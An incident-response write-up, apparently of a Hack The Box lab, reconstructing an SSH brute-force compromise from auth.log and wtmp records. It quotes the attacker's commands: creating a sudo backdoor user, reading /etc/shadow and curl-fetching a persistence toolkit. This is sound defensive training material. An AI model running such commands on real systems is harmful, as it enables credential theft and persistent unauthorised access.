# HTB Sherlock: Brutus — Linux Authentication & Binary `wtmp` Forensics

## 1. Investigation Overview
**Brutus** is a Blue Team / Incident Response investigation analyzing compromised Linux authentication artifacts (`auth.log` and binary `wtmp` session logs) following an automated SSH brute-force attack against a Confluence server. The objective is to reconstruct the complete attack timeline—from initial brute-force entry and interactive session tracking to backdoor user creation, privilege escalation, and post-exploitation credential/tool activity.

## 2. Evidence Artifacts & Custom Tooling
- **Evidence Analyzed (Offline Static Triage):**
  - `auth.log` — Plain-text PAM, SSHD, `useradd`/`usermod`, and `sudo` audit logs
  - `wtmp` — Binary Linux login/logout session records
- **Custom Parser Included:** [`utmp.py`](./utmp.py) — Python script utilizing the `struct` and `datetime` modules to unpack 384-byte `utmp`/`wtmp` C-structs (`hi32s4s32s256shhiii4i20s`) into human-readable UTC timestamps, session types (`USER_PROCESS`, `DEAD_PROCESS`), usernames, and source IPs.

## 3. Investigative Steps & Key Findings

### Step 1: Identify Brute-Force Source & Initial Compromise (`auth.log`)
Filtering `auth.log` for failed and accepted SSH authentication events isolated the attacker's IP address and the exact timestamp of initial access:

```bash
# Count failed SSH password attempts per source IP
grep "Failed password" auth.log | awk '{print $(NF-3)}' | sort | uniq -c | sort -nr

# Locate successful SSH logins
grep "Accepted" auth.log
```

- **Attacker Source IP:** `65.2.161.68` conducted automated SSH brute-forcing against `root`.
- **Compromised Account:** `root` (via SSH password authentication).
- **Initial Access Timestamp (UTC):** `2024-03-06 06:32:45` (`Accepted password for root from 65.2.161.68 port 34782 ssh2`).

### Step 2: Parse Binary `wtmp` Session Records (`utmp.py`)
Because `wtmp` stores session records in a fixed 384-byte binary C-structure (`struct utmp`), standard text utilities (`grep`/`cat`) cannot parse it reliably. Running [`utmp.py`](./utmp.py) unpacked each 384-byte record and converted Unix epoch timestamps into UTC:

```bash
python3 utmp.py wtmp
```

- Correlated SSH session IDs (`37` and `49`) between `auth.log` and `wtmp` (`type=7` `USER_PROCESS` login and `type=8` `DEAD_PROCESS` logout) to verify interactive shell duration and secondary logins.

### Step 3: Track Backdoor Creation & Privilege Escalation
Inspecting account modification logs in `auth.log` immediately following the `06:32:45` `root` login revealed how the attacker established persistent privileged access:

```bash
grep -E "useradd|usermod|groupadd|sudo" auth.log
```

- **Backdoor User Created:** `cyberjunkie` (`useradd` executed at `06:34:18 UTC`).
- **Privilege Escalation:** Added `cyberjunkie` to the `sudo` group (`usermod -aG sudo cyberjunkie` at `06:35:15 UTC`).
- **Secondary SSH Login:** At `06:37:24 UTC`, the attacker authenticated directly as `cyberjunkie` from `65.2.161.68` (Session `49`).

### Step 4: Reconstruct Post-Exploitation Commands (`sudo` Audit Trail)
Reviewing `sudo` command executions for `cyberjunkie` in `auth.log` exposed the attacker's post-exploitation actions:

```bash
grep "sudo:" auth.log | grep "cyberjunkie"
```

- **`06:39:38 UTC` — Credential Dumping:** Executed `sudo /usr/bin/cat /etc/shadow` to extract local password hashes.
- **`06:40:10 UTC` — External Script Retrieval:** Executed `sudo /usr/bin/curl https://raw.githubusercontent.com/montysecurity/linper/main/linper.sh` to fetch a Linux persistence toolkit.

## 4. Reconstructed Incident Timeline (UTC)

| Timestamp (UTC) | ATT&CK Phase | Artifact Source | Event Details |
| :--- | :--- | :--- | :--- |
| `06:31:31 – 06:32:44` | Credential Access | `auth.log` | Automated SSH brute-force attempts against `root` from `65.2.161.68` |
| `06:32:45` | Initial Access | `auth.log`, `wtmp` | Successful SSH password login as `root` from `65.2.161.68` (Session `37`) |
| `06:34:18` | Persistence | `auth.log` | Local user `cyberjunkie` created via `useradd` |
| `06:35:15` | Privilege Escalation | `auth.log` | `cyberjunkie` added to `sudo` group via `usermod` |
| `06:37:24` | Persistence Verification | `auth.log`, `wtmp` | Attacker authenticated via SSH as `cyberjunkie` from `65.2.161.68` (Session `49`) |
| `06:39:38` | Credential Dumping | `auth.log` | `cyberjunkie` read `/etc/shadow` via `sudo /usr/bin/cat` |
| `06:40:10` | Tool Transfer | `auth.log` | `cyberjunkie` downloaded `linper.sh` via `sudo /usr/bin/curl` |

## 5. Defensive Hardening & Detection Takeaways
- **Disable Root & Password SSH Logins:** Set `PermitRootLogin no` and `PasswordAuthentication no` in `/etc/ssh/sshd_config` to enforce key-based authentication.
- **Rate-Limit SSH:** Deploy **Fail2Ban** or firewall rate-limiting rules (`ufw`/`iptables`) to block automated brute-force sources.
- **SIEM Detection Rules:** Alert on `useradd`, `usermod -aG sudo`, and anomalous `sudo` executions accessing `/etc/shadow` or invoking network utilities (`curl`/`wget`).

This write-up was generated with the assistance of AI based on my own personal short lab notes(notes) and terminal command `history`(history).
